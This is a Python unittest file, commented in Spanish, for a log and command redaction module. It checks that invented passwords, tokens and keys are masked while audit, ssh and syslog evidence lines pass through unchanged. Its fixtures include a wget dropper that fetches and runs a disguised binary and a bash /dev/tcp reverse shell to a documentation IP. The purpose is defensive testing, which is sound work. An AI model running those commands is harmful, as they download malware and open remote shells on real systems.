"""0.1.2 · límites · L4-1: secretos sin forma conocida, por contexto y entropía, sin tapar evidencia.

El filtro de 02-H8 era por forma (nombre de secreto, opción de una herramienta conocida, prefijo de llave). Aquí, lo que
se le escapaba (un nombre con raíz débil, una opción genérica, un argumento tras el nombre de la clave, lo que se pasa por
la entrada estándar a quien lee una clave, un UUID que es un token, más prefijos de llaves) y lo que NUNCA debe taparse
(IP, huellas, rutas, ids, palabras), tomado de líneas reales de registros y órdenes.

Corre con:  python -m unittest discover -s tests
"""
import os

os.environ["ARX_LANG"] = "es"

import re  # noqa: E402
import shutil  # noqa: E402
import sys  # noqa: E402
import tempfile  # noqa: E402
import time  # noqa: E402
import unittest  # noqa: E402

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", "src"))

from arx import redact  # noqa: E402
from unittest import mock  # noqa: E402

UUID = "3f2a9b1c-7d4e-4f5a-8b6c-1d2e3f4a5b6c"

LEAKS = {
    # raíz débil en el nombre, valor aleatorio
    "MAILGUN_KEY=Zq81mXk2pL0vB7nR4tW9yE3u": "Zq81mXk2pL0vB7nR4tW9yE3u",
    "export STRIPE_KEY='Xk29fjQ02lmZpq88vB2'": "Xk29fjQ02lmZpq88vB2",
    f"HEROKU_API_KEY={UUID}": UUID,
    f'curl -H "X-Api-Key: {UUID}" https://api.example': UUID,
    "curl 'https://s3.example/o?X-Amz-Credential=AKIDEXAMPLE%2F2026&X-Amz-Signature=8f3b2a1c9d7e6f5a4b3c2d1e0f9a8b7c'":
        "8f3b2a1c9d7e6f5a4b3c2d1e0f9a8b7c",
    "GET /download?file=x.zip&sig=Hq2Lr8Xv0Pz5Kd1Ma9Nc3Bt": "Hq2Lr8Xv0Pz5Kd1Ma9Nc3Bt",
    "curl https://api.example/v1/q?key=3f2a9b1c7d4e4f5a8b6c1d2e3f4a5b6c&q=x": "3f2a9b1c7d4e4f5a8b6c1d2e3f4a5b6c",
    "SESSION_SALT=Ab3dE6gH9jK2mN5pQ8sT": "Ab3dE6gH9jK2mN5pQ8sT",
    '{"session": "f9a8b7c6-d5e4-4f3a-9b2c-1d0e9f8a7b6c"}': "f9a8b7c6-d5e4-4f3a-9b2c-1d0e9f8a7b6c",
    "LICENSE_KEY=ABCD7-EFGH2-JKLM9-NPQR4": "ABCD7-EFGH2-JKLM9-NPQR4",
    # una opción genérica con raíz de secreto
    "app --auth 'Xy7#pQ2!mn'": "Xy7#pQ2!mn",
    "backup-tool --key Zm9vYmFyYmF6cXV4MTIzNDU2 --dest /srv": "Zm9vYmFyYmF6cXV4MTIzNDU2",
    "deploy --pw Hj4kL9mN2p": "Hj4kL9mN2p",
    "client --cred=Qw3rTy7UiO9pAs2D": "Qw3rTy7UiO9pAs2D",
    "notify --webhook-token 9f8e7d6c5b4a3928": "9f8e7d6c5b4a3928",
    # el argumento que sigue al nombre de la clave
    "aws configure set aws_secret_access_key wJalrXUtnFEMIK7MDENGbPxRfiCYEXAMPLEKEY":
        "wJalrXUtnFEMIK7MDENGbPxRfiCYEXAMPLEKEY",
    "git config --global github.token ghx9AbCdEf0123456789xyzQW": "ghx9AbCdEf0123456789xyzQW",
    "npm config set _authToken npmx7Fq2Lp9Zr4Vt1Ws8": "npmx7Fq2Lp9Zr4Vt1Ws8",
    # por la entrada estándar, a quien lee de ahí una clave
    "echo 'Hunter2024!' | sudo -S apt update": "Hunter2024!",
    "echo hunter2 | sudo -kS whoami": "hunter2",
    "printf '%s' 'S3cr3tPass' | docker login -u bob --password-stdin registry.example": "S3cr3tPass",
    "echo 'n3wPa55' | passwd --stdin bob": "n3wPa55",
    "echo kerbPass1 | kinit admin@CORP.EXAMPLE": "kerbPass1",
    'docker login --password-stdin <<< "S3cr3tPass"': "S3cr3tPass",
    "sudo -S <<< 'Hunter2024!' systemctl restart x": "Hunter2024!",
    # prefijos con forma propia (gitleaks / trufflehog); se arman al cargar la prueba (prefijo + cuerpo inventado) para
    # que el escáner de secretos del repositorio no tome por llave de verdad un ejemplo
    **{f"token {p}{b}": p + b for p, b in (
        ("ya29.", "a0AfH6SMBx3Kq9Zr2Lp7Vt1Ws8Nm4Yc6Ue0Ji5Hg"), ("dckr_pat_", "Ab3dE6gH9jK2mN5pQ8sT1vW4yZ7"),
        ("glptt-", "0123456789abcdef0123456789abcdef01234567"), ("key-", "3ax6xnjp29jd6fds4gc373sgvjxteol0"),
        ("lin_api_", "Ab3dE6gH9jK2mN5pQ8sT1vW4yZ7aB3dE6gH9jK2m"))},
}

# líneas reales (formato de syslog, auditd, nginx, órdenes de administración y de ataques): ni una letra cambia
CLEAN = (
    'type=SYSCALL msg=audit(1700000000.123:456): arch=c000003e syscall=59 success=yes exit=0 auid=1000 uid=0 ses=3 '
    'comm="bash" exe="/usr/bin/bash" key="arx-exec"',
    "type=SYSCALL msg=audit(1700000001.1:457): arch=c000003e syscall=257 success=no exit=-13 key=(null)",
    "Accepted password for bob from 203.0.113.5 port 51234 ssh2",
    "Failed password for invalid user admin from 198.51.100.23 port 40022 ssh2",
    "Accepted publickey for root from 192.0.2.10 port 22 ssh2: ED25519 SHA256:Xyz0aBcDeFgHiJkLmNoPqRsTuVwXyZ0123456789abc",
    "pam_unix(sshd:session): session opened for user root(uid=0) by (uid=0)",
    "New session 7 of user deploy.",
    "sudo: bob : TTY=pts/0 ; PWD=/home/bob ; USER=root ; COMMAND=/usr/bin/apt-get install nginx",
    "docker run -d --name web -e REDIS_KEY_PREFIX=app -p 8080:80 nginx:1.27",
    "kubectl get secret db-pass -o jsonpath={.data.password}",
    "kubectl create secret generic app --from-file=key.pem=/etc/ssl/private/app.key",
    "ssh-keygen -t ed25519 -f /root/.ssh/id_ed25519 -N ''",
    "apt-key adv --keyserver hkps://keyserver.ubuntu.com --recv-keys 7EA0A9C3F273FCD8",
    "gpg: key 7EA0A9C3F273FCD8: public key imported",
    "export SSH_AUTH_SOCK=/tmp/ssh-XXXXk2f9/agent.3141",
    "export GPG_KEY=0x7EA0A9C3F273FCD8",
    "git commit -m 'rotate session handling for auth middleware'",
    "aws s3 cp s3://b/db.sql.gz /var/backups/ --sse aws:kms "
    "--sse-kms-key-id arn:aws:kms:eu-west-1:123456789012:key/1a2b3c4d-5e6f-7a8b-9c0d-1e2f3a4b5c6d",
    "wget -q http://198.51.100.66:8080/bins/x86 -O /tmp/.x/kworker && chmod +x /tmp/.x/kworker",
    "bash -i >& /dev/tcp/203.0.113.77/4444 0>&1",
    "mysql: Access denied for user 'root'@'localhost' (using password: YES)",
    'postgres: FATAL: password authentication failed for user "app"',
    "session_id=12345 user=bob action=login result=ok",
    "license_type=enterprise license_expires=2027-01-01",
    'key="value" sort_key=created_at cache_key=user:42:profile',
    f"uuid={UUID} dev=/dev/sda1 type=ext4",
    f'blkid: /dev/vda1: UUID="{UUID}" TYPE="ext4"',
    '"fp_key": "auth_bruteforce|198.51.100.7"',
    "fp_key=port_scan|203.0.113.5 bfp=0123456789abcdef",
    "sort --key=2 /tmp/x.csv",
    "certbot renew --key-type ecdsa",
    "key_id=AKIDEXAMPLE1234 keyring=/etc/apt/trusted.gpg.d/x.gpg",
    "Invalid token provided by client 203.0.113.8",
    "the session key was rotated at 10:00",
    "HostKey /etc/ssh/ssh_host_ed25519_key",
    "auth: 3 failures; rhost=203.0.113.9 user=root",
    "echo $DB_PASS | sudo -S true",
    "echo hello | sudo tee /etc/motd",
    "printf 'x' | sha256sum",
)


class ContextualSecrets(unittest.TestCase):
    def setUp(self):
        _arx_env = mock.patch.dict(os.environ)  # lo que esta prueba cambie del entorno se devuelve al acabar
        _arx_env.start()
        self.addCleanup(_arx_env.stop)
        d = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, d, True)
        os.environ["ARX_STATE_DIR"] = os.path.join(d, "s")
        os.environ["ARX_CONFIG_DIR"] = os.path.join(d, "c")

    def test_secrets_without_a_known_shape_are_redacted(self):
        for text, secret in LEAKS.items():
            out = redact.scrub(text)
            self.assertNotIn(secret, out, text)
            self.assertIn(redact.redacted(), out, text)

    def test_the_name_or_option_stays_so_the_model_knows_there_was_one(self):
        self.assertEqual(redact.scrub("MAILGUN_KEY=Zq81mXk2pL0vB7nR4tW9yE3u"), "MAILGUN_KEY=" + redact.redacted())
        self.assertEqual(redact.scrub("app --auth 'Xy7#pQ2!mn' -v"), f"app --auth '{redact.redacted()}' -v")

    def test_evidence_and_ordinary_lines_are_left_alone(self):
        for text in CLEAN:
            self.assertEqual(redact.scrub(text), text)
            self.assertEqual(redact.scrub_free(text), text)

    def test_an_address_is_never_hidden_unless_it_is_the_secret_itself(self):
        """Lo que se tapa por contexto nunca se lleva una IP (ni sola ni pegada a otra cosa); bajo un nombre de clave
        explícito, la IP ES la clave (revisión L4, M9), salvo que el nombre hable de una dirección."""
        for text in ("session=10.0.0.5:8080", "--key 2001:db8:0:0::7", "SIG=198.51.100.1x7Zq",
                     "auth_server_ip=203.0.113.9", "proxy_password_host=10.0.0.1"):
            out = redact.scrub(text)
            for ip in re.findall(r"(?:\d{1,3}\.){3}\d{1,3}|2001:db8:0:0::7", text):
                self.assertIn(ip, out, text)
        for text in ("password=10.0.0.1", "DB_PASSWORD=10.0.0.1", "password=dead::beef", "PASSWORD=face:b00c::1",
                     "api_key=::ffff:10.0.0.1"):
            self.assertEqual(redact.scrub(text), text.split("=")[0] + "=" + redact.redacted(), text)


# Las fugas que encontró la revisión independiente (M10) y lo que tapaba siendo evidencia (B8). Las claves de prueba se
# arman al correr (la protección de empujes de GitHub no distingue una clave de mentira).
PW = "Xy7pQ2" + "mnRt8"
REVIEW_LEAKS = (f'chpasswd <<< "root:{PW}"', f"openssl passwd -6 '{PW}!'", f'useradd -p "$(openssl passwd -1 {PW})" bob',
         f'echo -e "{PW}\\n{PW}" | passwd root', f"echo {PW} | sudo --stdin id", f"lftp -u bob,{PW} ftp://h",
         f'echo "{PW}yAnz5TF+lXXJte14tji3zl=" | wg pubkey', f'ssh-keygen -N "{PW}" -f k', f"zip -P {PW} a.zip f",
         f"7z a -p{PW} a.7z f", f"unzip -P {PW} a.zip", f"net user bob {PW} /add", f'expect -c "send {PW}\\r"',
         f"vault kv put secret/x value={PW}", f"az login -u u -p {PW}",
         "heroku config:set API=3f2504e0-4f89-11d3-9a0c-" + "0305e82c3301", f"echo {PW} | chpasswd")
EVIDENCE = ("--key x7k2p9q4z.duckdns.org", "cache_key=9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08",
            "idempotency-key: 3f2504e0-4f89-11d3-9a0c-0305e82c3301", "object_key=uploads/2024/a.png")


class ReviewL4Secrets(unittest.TestCase):
    def test_what_goes_to_a_password_reader_or_a_password_option_is_hidden(self):
        for text in REVIEW_LEAKS:
            out = redact.scrub(text)
            self.assertNotIn(PW, out, text)
            self.assertNotIn("0305e82c3301", out, text)

    def test_evidence_is_not_hidden(self):
        for text in EVIDENCE:
            self.assertEqual(redact.scrub(text), text)

    def test_no_backtracking_blowup_in_what_is_piped_to_a_reader(self):
        for n in (30, 60, 200):
            for text in ("sudo echo " + "a" * n + "x", "echo " + "a" * n + "x | sudo -S id", "echo " + "a " * n + "|cat"):
                t0 = time.perf_counter()
                redact.scrub(text)
                self.assertLess(time.perf_counter() - t0, 0.5, (n, text[:40]))

    def test_a_uuid_without_context_is_an_id_and_with_context_a_token(self):
        self.assertEqual(redact.scrub(f"heroku apps:info --app {UUID}"), f"heroku apps:info --app {UUID}")
        self.assertNotIn(UUID, redact.scrub(f"heroku auth:token --api-key {UUID}"))
        self.assertNotIn(UUID, redact.scrub(f"Authorization: Bearer {UUID}"))

    def test_it_stays_cheap(self):
        """Un registro normal no puede pagar mucho más: la línea típica y la muy cargada, con su tope."""
        line = "sudo: bob : TTY=pts/0 ; PWD=/home/bob ; USER=root ; COMMAND=/usr/bin/curl -s https://example.com/x"
        heavy = ("sudo curl -u admin:P4ss -H 'X-Api-Key: Zq81mXk2pL0vB7nR4tW9yE3u' https://h/?key=abc&sig=Hq2Lr8Xv0Pz5"
                 " && wget --password=x https://h && echo 'pw' | sudo -S true; MAILGUN_KEY=Zq81mXk2pL0vB7nR4t ") * 2
        for text, budget_us in ((line, 400), (heavy, 2500)):
            redact.scrub(text)
            runs = []
            for _ in range(5):          # CPU de este proceso y la mejor tanda: no lo que tarde un equipo ocupado
                t = time.process_time()
                for _ in range(100):
                    redact.scrub(text)
                runs.append((time.process_time() - t) / 100 * 1e6)
            per = min(runs)
            self.assertLess(per, budget_us, f"{per:.0f} µs por línea")


if __name__ == "__main__":
    unittest.main()
